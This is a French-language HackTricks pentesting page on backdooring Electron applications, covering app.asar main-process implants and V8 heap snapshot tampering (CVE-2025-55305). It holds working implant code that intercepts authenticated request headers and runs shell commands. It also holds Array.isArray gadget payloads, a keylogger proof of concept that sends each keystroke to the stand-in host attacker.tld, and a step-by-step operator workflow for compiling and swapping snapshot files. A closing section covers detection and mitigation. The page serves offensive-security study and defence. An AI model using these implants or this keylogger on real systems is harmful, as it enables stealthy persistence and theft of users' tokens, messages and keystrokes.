# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Injection de code local et falsification d’instantanés dans Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Injection de code local dans Electron

Si vous pouvez modifier ou instrumenter une application Electron installée localement, vous pouvez peut-être lui faire exécuter du JavaScript arbitraire. Voir :


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Pour une interface de débogage locale de l’inspecteur Node ou des Chromium DevTools, voir [Abus de l’inspecteur Node/du débogage CEF](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Post-exploitation : implants dans ASAR/le processus principal

Si vous obtenez un **accès en écriture** au répertoire de ressources d’une application Electron, une méthode de post-exploitation très pratique consiste à **modifier `app.asar`** (ou le point d’entrée JS qu’il charge), puis à attendre que l’utilisateur relance l’application. Contrairement à une XSS limitée au moteur de rendu, le code chargé depuis le **processus principal** s’exécute dans l’**environnement d’exécution Node.js** de l’application ; il peut donc généralement accéder au **système de fichiers**, lancer des commandes, intercepter les API Electron, et examiner l’état authentifié de l’application.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Processus type :

1. Extrayez `app.asar` et identifiez le véritable fichier d’amorçage à partir de `package.json` (`main`) ou de la logique de démarrage existante.
2. Ajoutez un petit chargeur dans le **processus principal** (ou un hook de préchargement/dans le processus principal), puis reconstruisez l’archive.
3. Attendez que l’application redémarre et utilisez l’implant pour capturer les données d’exécution après que l’utilisateur a déverrouillé ou authentifié l’application de bureau.

Exemple minimal de modification du code d’amorçage :

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Conséquences pratiques :

- **Vol de données d’un client de confiance** : une fois que l’application de bureau a déchiffré ou chargé les données de l’utilisateur, l’implant peut les lire depuis l’environnement d’exécution. C’est pourquoi les **clients de messagerie chiffrée de bout en bout** (Signal/Slack/Mattermost) et les **coffres-forts/gestionnaires de secrets** restent des cibles intéressantes au niveau du terminal.
- **Abus de sessions et de jetons** : les implants Electron peuvent voler les cookies de l’application, les jetons porteurs, les en-têtes de requête, les fichiers d’espace de travail ou les identifiants de dépôt auxquels le client en cours d’exécution a accès (par exemple, ceux des extensions VS Code authentifiées ou des intégrations Git).
- **Rebond dans le contexte de la victime** : une application modifiée peut servir de proxy pour les requêtes via le poste de travail de la victime, en réutilisant son adresse IP, son empreinte TLS et sa session applicative plutôt que de se limiter à exfiltrer des jetons bruts.

> [!NOTE]
> Si la cible active **l’intégrité ASAR** / **OnlyLoadAppFromAsar** ou les **fusibles** d’Electron renforcés, vous devrez peut-être recourir à une autre méthode locale de chargement de code (par exemple, l’abus des fusibles ou la falsification d’instantanés). Consultez la page consacrée à l’injection spécifique à macOS pour découvrir d’autres options d’implant local et en savoir plus sur les fusibles.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Porte dérobée locale par falsification d’un instantané de tas V8 (Electron/Chromium) – CVE-2025-55305

Les applications basées sur Electron et Chromium désérialisent au démarrage un instantané de tas V8 préconstruit (`v8_context_snapshot.bin` et, éventuellement, `browser_v8_context_snapshot.bin`) afin d’initialiser chaque isolate V8 (principal, de préchargement, de rendu). Historiquement, les fusibles d’intégrité d’Electron ne considéraient pas ces instantanés comme du contenu exécutable ; ils échappaient donc à la fois aux contrôles d’intégrité fondés sur les fusibles et aux vérifications de signature de code du système d’exploitation. Par conséquent, le remplacement de l’instantané dans une installation modifiable par l’utilisateur permettait une exécution de code furtive et persistante dans l’application, sans modifier les binaires signés ni ASAR.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Points clés

- Lacune d’intégrité : `EnableEmbeddedAsarIntegrityValidation` et `OnlyLoadAppFromAsar` vérifient le JavaScript de l’application à l’intérieur d’ASAR, mais ne couvraient pas les instantanés de tas V8 (CVE-2025-55305). Chromium ne vérifie pas non plus l’intégrité des instantanés.<sup>[[3]](#references)[[4]](#references)</sup>
- Conditions préalables à l’attaque : écriture de fichiers dans le répertoire d’installation de l’application. C’est fréquent sur les systèmes où les applications Electron ou les navigateurs Chromium sont installés dans des chemins accessibles en écriture par l’utilisateur (par ex. %AppData%\Local sous Windows ; /Applications, avec certaines réserves, sous macOS).
- Effet : exécution fiable du code JavaScript de l’attaquant dans n’importe quel isolat en écrasant un élément intégré fréquemment utilisé (un « gadget »), ce qui permet la persistance et le contournement de la vérification de signature du code.
- Surface affectée : applications Electron (même avec les fusibles activés) et navigateurs basés sur Chromium qui chargent des instantanés depuis des emplacements accessibles en écriture par l’utilisateur.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Générer un instantané malveillant sans compiler Chromium

- Utilisez le paquet précompilé `electron-mksnapshot` pour compiler une charge utile JS dans un instantané et remplacer le fichier `v8_context_snapshot.bin` de l’application.<sup>[[5]](#references)[[6]](#references)</sup>

Charge utile minimale qui déclenche une exception lorsque `Array.isArray` est appelé :

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Routage de la charge utile selon l’isolat (exécuter du code différent dans le processus principal et le processus de rendu)

- Détection du processus principal : des variables globales propres à Node, comme `process.pid`, `process.binding()` ou `process.dlopen`, sont présentes dans l’isolat du processus principal.
- Détection du navigateur/processus de rendu : des variables globales propres au navigateur, comme `alert`, sont disponibles dans le contexte d’un document.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Exemple de gadget qui sonde une fois les capacités Node du processus principal

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>PoC de vol de données dans le contexte du navigateur/processus de rendu (par ex. Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Procédure opérateur

1) Écrivez `payload.js` pour écraser un élément intégré courant (par ex. `Array.isArray`) et, facultativement, adapter le comportement à chaque isolat.
2) Compilez l’instantané sans les sources de Chromium, en utilisant une version majeure de `electron-mksnapshot` correspondant à la version majeure d’Electron ciblée :<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Remplacez le ou les fichiers d’instantané de l’application cible selon le paramètre des fusibles :<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (utilisé par les processus autres que le processus principal et par le processus principal, sauf si le fusible distinct « separate-browser-snapshot » est activé)
   - `browser_v8_context_snapshot.bin` (utilisé par le processus principal lorsque `LoadBrowserProcessSpecificV8Snapshot` est activé)
4) Lancez l’application ; le gadget s’exécute chaque fois que l’élément intégré choisi est utilisé.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Remarques et considérations

- Contournement des contrôles d’intégrité/de signature : les fichiers d’instantané ne sont pas considérés comme des exécutables natifs par les contrôles de signature du code et, historiquement, n’étaient couverts ni par les fusibles d’Electron ni par les contrôles d’intégrité de Chromium.
- Persistance : le remplacement de l’instantané dans une installation accessible en écriture par l’utilisateur survit généralement aux redémarrages de l’application et donne l’apparence d’une application légitime signée.
- Navigateurs Chromium : le même principe de falsification s’applique à Chrome et à ses dérivés installés dans des emplacements accessibles en écriture par l’utilisateur. Chrome dispose d’autres mesures d’atténuation de l’intégrité, mais exclut explicitement les attaques physiquement locales de son modèle de menace.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Détection et mesures d’atténuation

- Traitez les instantanés comme du contenu exécutable et incluez-les dans les contrôles d’intégrité (correctif CVE-2025-55305).
- Privilégiez des emplacements d’installation accessibles en écriture uniquement par les administrateurs ; établissez une référence et surveillez les empreintes de `v8_context_snapshot.bin` et de `browser_v8_context_snapshot.bin`.
- Détectez les modifications précoces des fonctions intégrées à l’exécution et les changements inattendus des instantanés ; déclenchez une alerte lorsque les instantanés désérialisés ne correspondent pas aux valeurs attendues.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [JS-Tap v3 : post-exploitation des terminaux à l’aide d’implants JavaScript](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Contourner les vérifications d’intégrité du code pour installer localement des portes dérobées dans Signal, 1Password, Slack et d’autres applications](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Fusibles Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Intégrité ASAR d’Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Instantanés de démarrage personnalisés de V8](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium : désactiver le chargement de code non signé (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [FAQ sur la sécurité de Chrome : les attaques nécessitant un accès physique local sont hors périmètre](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
